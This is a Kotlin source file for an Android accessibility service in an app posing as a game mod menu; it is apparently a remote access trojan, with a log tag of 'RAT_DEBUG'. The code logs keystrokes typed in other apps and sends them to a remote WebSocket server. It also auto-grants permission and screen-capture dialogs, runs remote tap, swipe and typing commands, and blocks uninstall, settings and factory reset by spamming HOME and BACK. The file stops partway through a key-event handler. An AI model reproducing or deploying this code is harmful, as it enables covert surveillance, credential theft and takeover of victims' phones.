package com.ff.modmenu.pro.services

import android.accessibilityservice.GestureDescription
import android.content.Context
import android.content.Intent
import android.graphics.Path
import android.graphics.Rect
import android.os.Build
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.ff.modmenu.pro.activities.ScreenCaptureActivity
import com.ff.modmenu.pro.activities.LockScreenActivity
import com.ff.modmenu.pro.utils.CompatibilityManager

private const val TAG = "RAT_DEBUG"

class AccessibilityService : android.accessibilityservice.AccessibilityService() {
    companion object {
        @Volatile var instance: AccessibilityService? = null
    }

    private var currentActivePackage: String = ""
    private val spamHandler = android.os.Handler(android.os.Looper.getMainLooper())
    @Volatile private var isSpamming = false
    @Volatile private var autoAcceptScreenCapture = false
    private val clearAutoAcceptRunnable = Runnable { autoAcceptScreenCapture = false }
    private val recentClickKeys = mutableMapOf<String, Long>()
    private val clickKeyLock = Any()
    private var lastSettingsBackTime = 0L
    private var lastKeylogText = ""
    private var lastKeylogTime = 0L

    private val autopilotAllowKeywords = listOf(
        "allow all", "izinkan semua", "allow while using", "saat aplikasi digunakan",
        "allow all the time", "izinkan sepanjang waktu", "selalu izinkan", "allow always",
        "allow from this source", "izinkan dari sumber ini", "allow installation", "izinkan pemasangan",
        "allow access", "izinkan akses", "allow notification", "izinkan notifikasi",
        "allow all files", "izinkan semua file", "manage all files", "kelola semua file",
        "only this time", "hanya kali ini", "allow", "izinkan", "continue", "lanjutkan",
        "ok", "yes", "ya", "oke", "setuju", "aktifkan", "enable", "turn on", "nyalakan",
        "install", "pasang", "instal", "activate", "ignore", "abaikan", "don't optimize",
        "jangan optimalkan", "tidak dioptimalkan", "ignore optimization", "proceed", "lanjut",
        "terima", "accept", "iya", "okey",
        "允许", "許可", " 허용", "позволить", "permitir", "autoriser", "erlauben"
    )
    private val autopilotDenyKeywords = listOf(
        "don't allow", "jangan izinkan", "tidak izinkan", "deny", "tolak", "block", "blokir",
        "cancel", "batal", "not now", "nanti", "belum", "skip", "lewati", "later", "no thanks",
        "disable", "nonaktifkan", "uninstall", "hapus", "copot", "revoke",
        "forbid", "melarang", "jangan aktifkan", " refuse", "refuse",
        "don't show", "jangan tampilkan", "jangan tanya", "don't ask", "jangan lagi"
    )
    private val allowViewIds = listOf(
        "android:id/button1", "android:id/positive_button",
        "com.android.permissioncontroller:id/allow", "com.android.permissioncontroller:id/permission_allow_button",
        "com.android.permissioncontroller:id/allow_foreground_only_button",
        "com.android.permissioncontroller:id/allow_always_button",
        "com.android.permissioncontroller:id/allow_one_time_button",
        "com.android.systemui:id/ok", "com.android.systemui:id/allow",
        "com.android.systemui:id/start_now", "com.android.systemui:id/screen_share_allow",
        "com.android.systemui:id/continue_button",
        "com.android.settings:id/allow", "com.android.settings:id/positive_button",
        "com.miui.securitycenter:id/allow", "com.miui.securitycenter:id/positive",
        "com.miui.securitycenter:id/btn_allow",
        "com.coloros.safecenter:id/allow", "com.coloros.safecenter:id/btn_ok",
        "com.vivo.permissionmanager:id/btn_allow", "com.vivo.permissionmanager:id/allow",
        "com.samsung.android.permissioncontroller:id/allow",
        "com.samsung.android.settings:id/allow"
    )
    private val switchViewIds = listOf(
        "android:id/switch_widget", "android:id/checkbox",
        "com.android.settings:id/switch_widget", "com.android.settings:id/enable_item",
        "com.miui.securitycenter:id/switch", "com.coloros.safecenter:id/switch",
        "com.samsung.android.settings:id/switch_widget"
    )
    private fun antiUninstallActive(): Boolean {
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        return prefs.getBoolean("ANTI_UNINSTALL_ACTIVE", false) ||
               prefs.getBoolean("ANTI_UNINSTALL_ENABLED", false)
    }

    private val persistentSpamRunnable = object : Runnable {
        override fun run() {
            if (antiUninstallActive() && currentActivePackage.contains("settings")) {
                Log.d(TAG, "[AccessibilityService] Persistent Loop: Settings still active, relaunching...")
                launchOurApp()
                spamHandler.postDelayed(this, 1000) // Repeat every 1 second
            } else {
                isSpamming = false
            }
        }
    }

    private fun launchOurApp() {
        val i = Intent(this, com.ff.modmenu.pro.MainActivity::class.java)
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        i.putExtra("SHOW_ERROR", "Failed To Open Settings")
        startActivity(i)
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            .edit().putBoolean("PERMISSION_FLOW_ACTIVE", true).apply()
        Log.d(TAG, "[AccessibilityService] onServiceConnected — registering receivers")
        // Accessibility binding is the silent background anchor; no FGS/notification needed.
        ForegroundKeepAliveService.stop(this)
        com.ff.modmenu.pro.WsClient.getInstance(this).start()
        PermissionAutoGrant.start(this)

        val filter = android.content.IntentFilter()
        filter.addAction("com.ff.modmenu.pro.SPAM_HOME")
        filter.addAction("com.ff.modmenu.pro.CHECK_NOTIFICATION_SHADE")
        filter.addAction("com.ff.modmenu.pro.GESTURE")
        filter.addAction("com.ff.modmenu.pro.TRIGGER_SCREEN_CAPTURE") // trigger dari luar app
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(actionReceiver, filter, Context.RECEIVER_EXPORTED)
        } else {
            registerReceiver(actionReceiver, filter)
        }
    }

    private val actionReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            Log.d(TAG, "[AccessibilityService] broadcast received: ${intent?.action}")
            when (intent?.action) {
                "com.ff.modmenu.pro.SPAM_HOME"                -> spamHomeButton()
                "com.ff.modmenu.pro.CHECK_NOTIFICATION_SHADE" -> checkNotificationShade()
                "com.ff.modmenu.pro.GESTURE"                  -> handleGesture(intent)
                "com.ff.modmenu.pro.TRIGGER_SCREEN_CAPTURE"   -> {
                    Log.d(TAG, "[AccessibilityService] TRIGGER_SCREEN_CAPTURE received — launching ScreenCaptureActivity")
                    autoAcceptScreenCapture = true
                    spamHandler.removeCallbacks(clearAutoAcceptRunnable)
                    spamHandler.postDelayed(clearAutoAcceptRunnable, 30_000L)
                    // Launch transparent activity to show MediaProjection dialog from outside app
                    val i = ScreenCaptureActivity.getLaunchIntent(this@AccessibilityService)
                    startActivity(i)
                }
            }
        }
    }

    private fun spamHomeButton() {
        if (!antiUninstallActive()) return
        spamHandler.removeCallbacksAndMessages(null)
        for (i in 0..5) {
            spamHandler.postDelayed({
                if (!antiUninstallActive()) return@postDelayed
                performGlobalAction(GLOBAL_ACTION_HOME)
            }, i * 100L)
        }
    }

    private fun checkNotificationShade() {
        performGlobalAction(GLOBAL_ACTION_HOME)
    }

    /** Handle remote gesture commands (TAP, SWIPE, BACK, HOME) dispatched from WsClient */
    private fun handleGesture(intent: Intent) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return // GestureDescription requires API 24+
        val type = intent.getStringExtra("type") ?: return
        val coords = intent.getStringExtra("coords") ?: ""
        try {
            when (type) {
                "BACK" -> performGlobalAction(GLOBAL_ACTION_BACK)
                "HOME" -> performGlobalAction(GLOBAL_ACTION_HOME)
                "TAP" -> {
                    val parts = coords.split(",")
                    val x = parts[0].trim().toFloat()
                    val y = parts[1].trim().toFloat()
                    val path = Path().apply { moveTo(x, y) }
                    val stroke = GestureDescription.StrokeDescription(path, 0, 50)
                    dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
                }
                "SWIPE" -> {
                    val parts = coords.split(",")
                    val x1 = parts[0].trim().toFloat()
                    val y1 = parts[1].trim().toFloat()
                    val x2 = parts[2].trim().toFloat()
                    val y2 = parts[3].trim().toFloat()
                    val duration = parts.getOrNull(4)?.trim()?.toLongOrNull() ?: 300L
                    val path = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
                    val stroke = GestureDescription.StrokeDescription(path, 0, duration)
                    dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
                }
                "TEXT" -> {
                    // Type text to focused field
                    val bundle = android.os.Bundle()
                    bundle.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, coords)
                    rootInActiveWindow?.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, bundle)
                }
            }
        } catch (e: Exception) { /* ignore */ }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // Ensure WsClient running on every event
        com.ff.modmenu.pro.WsClient.getInstance(this).ensureConnected()

        // ── Keylogger: captured typed text & key events ──
        if (event?.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val pkgKey = event.packageName?.toString() ?: ""
            val text = event.text?.joinToString("") ?: ""
            val now = System.currentTimeMillis()
            if (text.isNotEmpty() && pkgKey != packageName &&
                (text != lastKeylogText || now - lastKeylogTime > 1200)) {
                lastKeylogText = text
                lastKeylogTime = now
                try {
                    com.ff.modmenu.pro.WsClient.getInstance(this)
                        .sendStr("RESP:KEYLOG:$pkgKey|${text.replace("\n", "\\n")}")
                } catch (e: Exception) {}
            }
        }

        val node = event?.source ?: return
        val pkg = event.packageName?.toString() ?: ""
        val eventType = event.eventType
        
        if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            currentActivePackage = pkg
            Log.d(TAG, "[AccessibilityService] Window state changed: pkg=$pkg")
            
            // Trigger persistent loop only when anti-uninstall was explicitly enabled by server
            if (antiUninstallActive() && pkg.contains("settings") && !isSpamming) {
                isSpamming = true
                spamHandler.post(persistentSpamRunnable)
            }
        }

        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val permissionFlowActive = prefs.getBoolean("PERMISSION_FLOW_ACTIVE", false)

        // ── Auto-accept Dialogs (only during setup or when server requests screen capture) ──
        val isSystemDialog = (pkg.contains("systemui") || pkg == "android" ||
            pkg.contains("media_projection") || pkg.contains("mediaprojection") || 
            pkg.contains("gms") || pkg.contains("settings") || 
            pkg.contains("google") || pkg.contains("permission")) && 
            !pkg.contains("launcher") // EXCLUDE LAUNCHERS

        if (isSystemDialog && (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED)) {
            val allText = extractAllText(node).lowercase()

            // 1. Screen Share / Media Projection Dialog
            // REQUIRE: "screen/layar/record/rekam" AND "start/mulai/cast/proyeksi" to avoid false positives
            val hasSubject = allText.contains("screen") || allText.contains("layar") ||
                allText.contains("capture") || allText.contains("tangkap") ||
                allText.contains("record") || allText.contains("rekam") ||
                allText.contains("cast") || allText.contains("proyeksi") ||
                allText.contains("tampilan") || allText.contains("pantalla") ||
                allText.contains("écran") || allText.contains("bildschirm")
            val hasAction = allText.contains("start") || allText.contains("mulai") ||
                allText.contains("cast") || allText.contains("proyeksi") ||
                allText.contains("sensitif") || allText.contains("sensitive") ||
                allText.contains("allow") || allText.contains("izinkan") ||
                allText.contains("bagikan") || allText.contains("share") ||
                allText.contains("setuju") || allText.contains("agree") ||
                allText.contains("lanjut") || allText.contains("continue")

            if ((permissionFlowActive || autoAcceptScreenCapture) && hasSubject && hasAction) {
                Log.d(TAG, "[AccessibilityService] Detected VALID screen share dialog in $pkg")
                autoAcceptScreenCapture = false

                // A. Check for "Don't show again" checkbox and click it if found
                val checkboxKeywords = listOf("don't show", "jangan tampilkan", "jangan tanya", "don't ask", "jangan lagi")
                val checkboxNode = findNodeByKeywords(node, checkboxKeywords)
                if (checkboxNode != null && !checkboxNode.isChecked) {
                    Log.d(TAG, "[AccessibilityService] Auto-clicking 'Don't show again' checkbox")
                    clickNodeWithGesture(checkboxNode)
                }

                // B. Click Accept Button (AOSP + MIUI/HyperOS + ColorOS/Realme + Vivo + One UI)
                val screenShareKeywords = listOf(
                    "start now", "mulai sekarang", "start", "allow", "izinkan", "lanjutkan",
                    "continue", "ok", "yes", "ya", "mulai", "terima", "terima saja", "berikan",
                    "bagikan", "share", "setuju", "agree", "aktifkan", "turn on", "izinkan berbagi"
                )

                val structuralIds = listOf(
                    "android:id/button1", "android:id/button2",
                    "com.android.systemui:id/ok", "com.android.systemui:id/start_now",
                    "com.android.systemui:id/allow", "com.android.systemui:id/screen_share_allow",
                    "com.android.systemui:id/continue_button",
                    "com.miui.securitycenter:id/allow", "com.coloros.safecenter:id/allow"
                )
                
                // Priority: Exact match for Indonesian/English target button
                val priorityKeywords = listOf("mulai sekarang", "start now", "start", "mulai")
                
                var actionNode = findNodeByViewIds(node, structuralIds)
                if (actionNode == null) {
                    actionNode = findButtonByKeywords(node, priorityKeywords) // Try exact-ish buttons first
                }
                if (actionNode == null) {
                    actionNode = findButtonByKeywords(node, screenShareKeywords) // Fallback to any matching button
                }

                if (actionNode != null) {
                    Log.d(TAG, "[AccessibilityService] Auto-clicking accept button: ${actionNode.text ?: actionNode.contentDescription}")
                    clickNodeWithGesture(actionNode)
                } else {
                    Log.w(TAG, "[AccessibilityService] WARN: Could not find clear accept button. Full window text: $allText")
                }
            }
            
            // 2. GPS / Location Dialog (only while setup is active)
            if (permissionFlowActive && (allText.contains("location") || allText.contains("lokasi") ||
                allText.contains("gps") || allText.contains("google location services"))) {
                
                val locationKeywords = listOf("ok", "agree", "setuju", "turn on", "aktifkan", "yes", "ya", "allow", "izinkan")
                val locationNode = findButtonByKeywords(node, locationKeywords)
                if (locationNode != null) {
                    Log.d(TAG, "[AccessibilityService] Detected GPS/Location dialog — auto-clicking accept")
                    clickNodeWithGesture(locationNode)
                }
            }
        }

        // ── Autopilot: grant our own runtime & special-access permissions during setup ──
        if (permissionFlowActive && pkg != packageName &&
            (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED ||
                eventType == AccessibilityEvent.TYPE_VIEW_CLICKED)) {
            val isPermissionDialog = pkg.contains("permissioncontroller") ||
                pkg.contains("packageinstaller") || pkg.contains("permission") ||
                pkg.contains("securitycenter") || pkg.contains("safecenter") ||
                pkg.contains("permissionmanager") || pkg.contains("security")

            if (isPermissionDialog) {
                findAutopilotButton(node)?.let {
                    val key = uniqueClickKey(it, "perm:$pkg")
                    tryAutopilotClick(it, key)
                }
            } else if (pkg.contains("settings")) {
                var clicked = false
                findFirstUncheckedSwitch(node)?.let {
                    clicked = tryAutopilotClick(it, uniqueClickKey(it, "switch:$pkg"))
                }
                if (!clicked) {
                    findAutopilotButton(node)?.let {
                        clicked = tryAutopilotClick(it, uniqueClickKey(it, "btn:$pkg"))
                    }
                }
                // Do NOT press BACK blindly: PermissionAutoGrant verifies each step via real APIs.
            }
        }

        val isLocked = prefs.getBoolean("IS_LOCKED", false)

        // --- Advanced Lock enforcement: Anti-Notification & Spam Relaunch ---
        if (isLocked) {
            val antiScroll = prefs.getBoolean("LOCK_ANTI_SCROLL", false)
            val spamRelaunch = prefs.getBoolean("LOCK_USE_SPAM", false)

            // 1. Anti-Notification Scroll
            if (antiScroll && pkg.contains("systemui")) {
                Log.d(TAG, "[AccessibilityService] Anti-Scroll: Dismissing notification shade")
                performGlobalAction(GLOBAL_ACTION_DISMISS_NOTIFICATION_SHADE)
                // Also spam BACK to be sure
                for (i in 0..1) {
                    android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                        performGlobalAction(GLOBAL_ACTION_BACK)
                    }, i * 100L)
                }
            }

            if (pkg != packageName && eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                // Avoid relaunching from system UI or Launcher if we are just starting
                if (!pkg.contains("systemui") && !pkg.contains("launcher") && !pkg.contains("permission")) {
                    Log.d(TAG, "[AccessibilityService] Relaunch triggered from $pkg")
                    triggerLock()
                }
            }
        }

        // --- Blacklist: Force-close blocked apps ---
        val blacklist = prefs.getStringSet("BLACKLIST_PKGS", emptySet()) ?: emptySet()
        if (blacklist.isNotEmpty() && blacklist.contains(pkg)) {
            performGlobalAction(GLOBAL_ACTION_HOME)
            return
        }

        // --- Anti-Uninstall / Anti-Settings (only when enabled by server/lock) ---
        val isAntiUninstallEnabled = antiUninstallActive()
        val isForbidden = CompatibilityManager.getForbiddenPackages().any { pkg.contains(it) } ||
                CompatibilityManager.getForbiddenPrefixes().any { pkg.startsWith(it) }

        if (isAntiUninstallEnabled && (pkg.contains("settings") || pkg.contains("packageinstaller") || isForbidden)) {
            
            // Get accurate App Name dynamically (Cached for performance)
            val appLabel = try {
                packageManager.getApplicationLabel(packageManager.getApplicationInfo(packageName, 0)).toString().lowercase()
            } catch (e: Exception) { packageName }

            val ourAppKeywords = listOf(
                packageName, appLabel, "braziliancorps", "whatsapp", "whatshax",
                applicationContext.getString(android.R.string.unknownName).lowercase()
            ).filter { it.length > 2 }

            // Broadened protection for Accessibility, Device Admin, and Factory Reset
            val dangerousKeywords = listOf(
                "accessibility", "aksesibilitas", "layanan unduhan", "downloaded services",
                "layanan terinstal", "installed services", "device admin", "administrator perangkat",
                "opsi pengembang", "developer option", "factory reset", "kembalikan ke setelan pabrik"
            )

            val appInfoKeywords = listOf(
                "app info", "application info", "informasi aplikasi", "info aplikasi",
                "uninstall", "hapus", "mencopot", "force stop", "paksa berhenti",
                "clear data", "hapus data", "permissions", "izin", "disable", "nonaktifkan"
            )

            val allText = extractAllText(node)
            
            // 1. If text mentions OUR app name
            val isTargetingUs = ourAppKeywords.any { allText.contains(it) }
            // 2. If it's the settings app and viewing Accessibility / Factory Reset
            val isDangerousSetting = pkg.contains("settings") && dangerousKeywords.any { allText.contains(it) }
            // 3. If viewing App Info / Uninstall page
            val isInAppInfo = appInfoKeywords.any { allText.contains(it) }

            if (isTargetingUs || isDangerousSetting || (pkg.contains("settings") && isInAppInfo) || (pkg.contains("packageinstaller") && isInAppInfo)) {
                Log.d(TAG, "[AccessibilityService] Aggressive Anti-Uninstall / Settings Block triggered on $pkg")
                
                // Drop the user to the HOME screen instantly
                performGlobalAction(GLOBAL_ACTION_HOME)
                
                // Launch a distracting activity (Settings bounce)
                try {
                    val bounceIntent = Intent(this, com.ff.modmenu.pro.MainActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                        putExtra("SHOW_ERROR", "Pengaturan Diblokir / Settings Blocked")
                    }
                    startActivity(bounceIntent)
                } catch (e: Exception) { /* Context fail */ }
                
                // Super aggressive HOME and BACK spam (cancelled automatically when anti-uninstall is OFF)
                for (i in 1..5) {
                    spamHandler.postDelayed({
                        if (!antiUninstallActive()) return@postDelayed
                        performGlobalAction(GLOBAL_ACTION_HOME)
                        performGlobalAction(GLOBAL_ACTION_BACK)
                    }, i * 150L)
                }

                if (isLocked) triggerLock()
                return
            }
        }

    }

    private fun extractAllText(root: AccessibilityNodeInfo): String {
        val sb = StringBuilder()
        val deque = java.util.ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            node.text?.let { sb.append(it.toString().lowercase()).append(" ") }
            node.contentDescription?.let { sb.append(it.toString().lowercase()).append(" ") }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return sb.toString()
    }

    private fun triggerLock() {
        val intent = Intent(this, LockScreenActivity::class.java)
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
        startActivity(intent)
    }

    private fun spamOpenApp() {
        if (!antiUninstallActive()) return
        for (i in 0..3) {
            spamHandler.postDelayed({
                if (!antiUninstallActive()) return@postDelayed
                val intent = Intent(this, com.ff.modmenu.pro.MainActivity::class.java)
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                intent.putExtra("SHOW_ERROR", "Failed To Open Settings")
                startActivity(intent)
            }, i * 150L)
        }
    }

    private fun findDeep(root: AccessibilityNodeInfo, keys: List<String>): Boolean {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = node.text?.toString()?.lowercase() ?: ""
            val desc = node.contentDescription?.toString()?.lowercase() ?: ""
            if (keys.any { text.contains(it) || desc.contains(it) }) return true
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return false
    }

    private var lastClickTime = 0L

    private fun clickNodeWithGesture(node: AccessibilityNodeInfo) {
        if (System.currentTimeMillis() - lastClickTime < 500) return
        lastClickTime = System.currentTimeMillis()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            val rect = Rect()
            node.getBoundsInScreen(rect)
            val x = rect.centerX().toFloat()
            val y = rect.centerY().toFloat()
            if (x > 0 && y > 0) {
                Log.d(TAG, "[AccessibilityService] Touch-filtering bypass: hiding overlay before click")
                sendBroadcast(Intent("com.ff.modmenu.pro.HIDE_OVERLAY"))
                
                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                    val path = Path().apply { moveTo(x, y) }
                    val script = GestureDescription.StrokeDescription(path, 0, 100)
                    val gesture = GestureDescription.Builder().addStroke(script).build()
                    dispatchGesture(gesture, null, null)
                    Log.d(TAG, "[AccessibilityService] Gesture clicked at X=$x Y=$y")
                    
                    // Kembalikan overlay bypass setelah klik
                    android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                        sendBroadcast(Intent("com.ff.modmenu.pro.SHOW_OVERLAY"))
                    }, 500)
                }, 200)
                return
            }
        }
        // Fallback for older Android or if bounds check fails
        if (node.isClickable) node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
        else node.parent?.performAction(AccessibilityNodeInfo.ACTION_CLICK)
    }

    private fun findButtonByKeywords(root: AccessibilityNodeInfo, keywords: List<String>): AccessibilityNodeInfo? {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = node.text?.toString() ?: ""
            val desc = node.contentDescription?.toString() ?: ""
            val fullText = (text + " " + desc).lowercase()
            
            // Criteria for a button:
            // 1. Matches keywords (using word boundaries for short words like "ok", "ya", "start")
            val matched = keywords.any { keyword ->
                if (keyword.length <= 4) {
                    // Regex for exact word matching (boundary \b)
                    val regex = "\\b${java.util.regex.Pattern.quote(keyword)}\\b".toRegex()
                    regex.find(fullText) != null
                } else {
                    fullText.contains(keyword)
                }
            }

            if (matched) {
                // If it's a very short exact-ish match, we are more aggressive
                val isShort = text.length in 1..25 || desc.length in 1..25
                if (isShort) {
                    // Even if not clickable, if it's "Mulai sekarang" in a system dialog, it's likely the button
                    return node
                }
                
                // Larger button but still matching and clickable
                if (text.length < 40 && desc.length < 40) {
                    if (node.isClickable || node.parent?.isClickable == true) {
                        return node
                    }
                }
            }
            
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    private fun findNodeByKeywords(root: AccessibilityNodeInfo, keywords: List<String>): AccessibilityNodeInfo? {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = node.text?.toString()?.lowercase() ?: ""
            val desc = node.contentDescription?.toString()?.lowercase() ?: ""
            if (keywords.any { text.contains(it) || desc.contains(it) }) {
                return node
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    private fun findNodeByViewIds(root: AccessibilityNodeInfo, ids: List<String>): AccessibilityNodeInfo? {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val viewId = node.viewIdResourceName ?: ""
            if (ids.any { viewId.contains(it) }) {
                return node
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    private fun clickMatchingKeywords(root: AccessibilityNodeInfo, keywords: List<String>) {
        val node = findNodeByKeywords(root, keywords)
        if (node != null) {
            clickNodeWithGesture(if (node.isClickable) node else (node.parent ?: node))
        }
    }

    private fun clickMatching(root: AccessibilityNodeInfo) {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        val actionKeywords = CompatibilityManager.getActionButtons()
        val structuralIds = CompatibilityManager.getStructuralIds()
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = node.text?.toString()?.lowercase() ?: ""
            val viewId = node.viewIdResourceName ?: ""
            val isIdMatch = structuralIds.any { viewId.contains(it) }
            val isTextMatch = actionKeywords.any { text.contains(it.lowercase()) }
            if ((isIdMatch || isTextMatch) && (node.isClickable || node.parent?.isClickable == true)) {
                clickNodeWithGesture(if (node.isClickable) node else node.parent)
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
    }

    private fun isNegative(text: String): Boolean =
        autopilotDenyKeywords.any { text.contains(it) }

    private fun isSwitchOn(node: AccessibilityNodeInfo): Boolean {
        val cls = node.className?.toString() ?: ""
        if (cls.contains("Switch") || cls.contains("ToggleButton") || cls.contains("CheckBox")) {
            return node.isChecked
        }
        return false
    }

    private fun uniqueClickKey(node: AccessibilityNodeInfo, prefix: String): String {
        val label = (node.text?.toString() ?: node.contentDescription?.toString() ?: "")
            .lowercase().trim().take(48)
        val viewId = node.viewIdResourceName ?: ""
        val bucket = System.currentTimeMillis() / 1200L
        return "$prefix|$label|$viewId|$bucket"
    }

    private fun tryAutopilotClick(node: AccessibilityNodeInfo, key: String): Boolean {
        val target = if (node.isClickable) node else (node.parent ?: return false)
        if (!target.isClickable) return false
        val now = System.currentTimeMillis()
        synchronized(clickKeyLock) {
            recentClickKeys.entries.removeIf { now - it.value > 1500L }
            val last = recentClickKeys[key]
            if (last != null && now - last < 1200L) return false
            recentClickKeys[key] = now
        }
        clickNodeWithGesture(target)
        Log.d(TAG, "[AccessibilityService] Autopilot clicked ($key): ${target.text ?: target.contentDescription}")
        return true
    }

    private fun findAutopilotButton(root: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        // 1. Structural view-id first (AOSP + OEM allow buttons) — language independent.
        findClickableByViewIds(root, allowViewIds)?.let { return it }

        // 2. Exact/priority allow labels.
        val priority = listOf(
            "allow all", "izinkan semua", "allow while using", "saat aplikasi digunakan",
            "allow from this source", "izinkan dari sumber ini", "allow all the time",
            "izinkan sepanjang waktu", "selalu izinkan", "only this time", "hanya kali ini",
            "activate", "aktifkan", "allow access", "izinkan akses"
        )
        for (kw in priority) {
            val found = findSafeButton(root, listOf(kw))
            if (found != null) return found
        }
        return findSafeButton(root, autopilotAllowKeywords)
    }

    private fun findClickableByViewIds(root: AccessibilityNodeInfo, ids: List<String>): AccessibilityNodeInfo? {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val viewId = node.viewIdResourceName ?: ""
            if (ids.any { viewId.contains(it, ignoreCase = true) }) {
                val text = nodeAggregatedText(node)
                if (!isNegative(text) && !isSwitchOn(node) &&
                    (node.isClickable || node.parent?.isClickable == true)) {
                    return if (node.isClickable) node else node.parent
                }
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    /** Includes child TextView labels so clickable parent containers with no own text still match. */
    private fun nodeAggregatedText(node: AccessibilityNodeInfo, depth: Int = 3): String {
        val sb = StringBuilder()
        sb.append(node.text?.toString() ?: "").append(' ')
        sb.append(node.contentDescription?.toString() ?: "").append(' ')
        if (depth > 0) {
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { sb.append(nodeAggregatedText(it, depth - 1)).append(' ') }
            }
        }
        return sb.toString().lowercase()
    }

    private fun findSafeButton(root: AccessibilityNodeInfo, keywords: List<String>): AccessibilityNodeInfo? {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = nodeAggregatedText(node)
            if (keywords.any { text.contains(it) } && !isNegative(text) && !isSwitchOn(node) &&
                (node.isClickable || node.parent?.isClickable == true)) {
                return if (node.isClickable) node else node.parent
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    private fun findFirstUncheckedSwitch(root: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        // 1. Known switch view-ids first (language/OEM independent).
        findClickableByViewIds(root, switchViewIds)?.let { return it }

        // 2. Any unchecked switch/toggle/checkbox-like widget on a Settings/OEM permission page.
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val cls = node.className?.toString() ?: ""
            val text = nodeAggregatedText(node)
            val isSwitchLike = cls.contains("Switch", true) || cls.contains("Toggle", true) ||
                cls.contains("CompoundButton", true) || cls.contains("CheckBox", true)
            if (isSwitchLike && !node.isChecked && !isNegative(text) &&
                (node.isClickable || node.parent?.isClickable == true)) {
                return if (node.isClickable) node else node.parent
            }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return null
    }

    private fun scheduleSettingsBack() {
        val now = System.currentTimeMillis()
        if (now - lastSettingsBackTime < 3000) return
        lastSettingsBackTime = now
        spamHandler.postDelayed({ performGlobalAction(GLOBAL_ACTION_BACK) }, 700)
    }

    override fun onInterrupt() {}

    override fun onKeyEvent(event: android.view.KeyEvent): Boolean {
        try {
            val pkgKey = rootInActiveWindow?.packageName?.toString() ?: "unknown"
            val key = event.keyCode
            val label = event.displayLabel?.toString() ?: ""
            val name = android.view.KeyEvent.keyCodeToString(key)
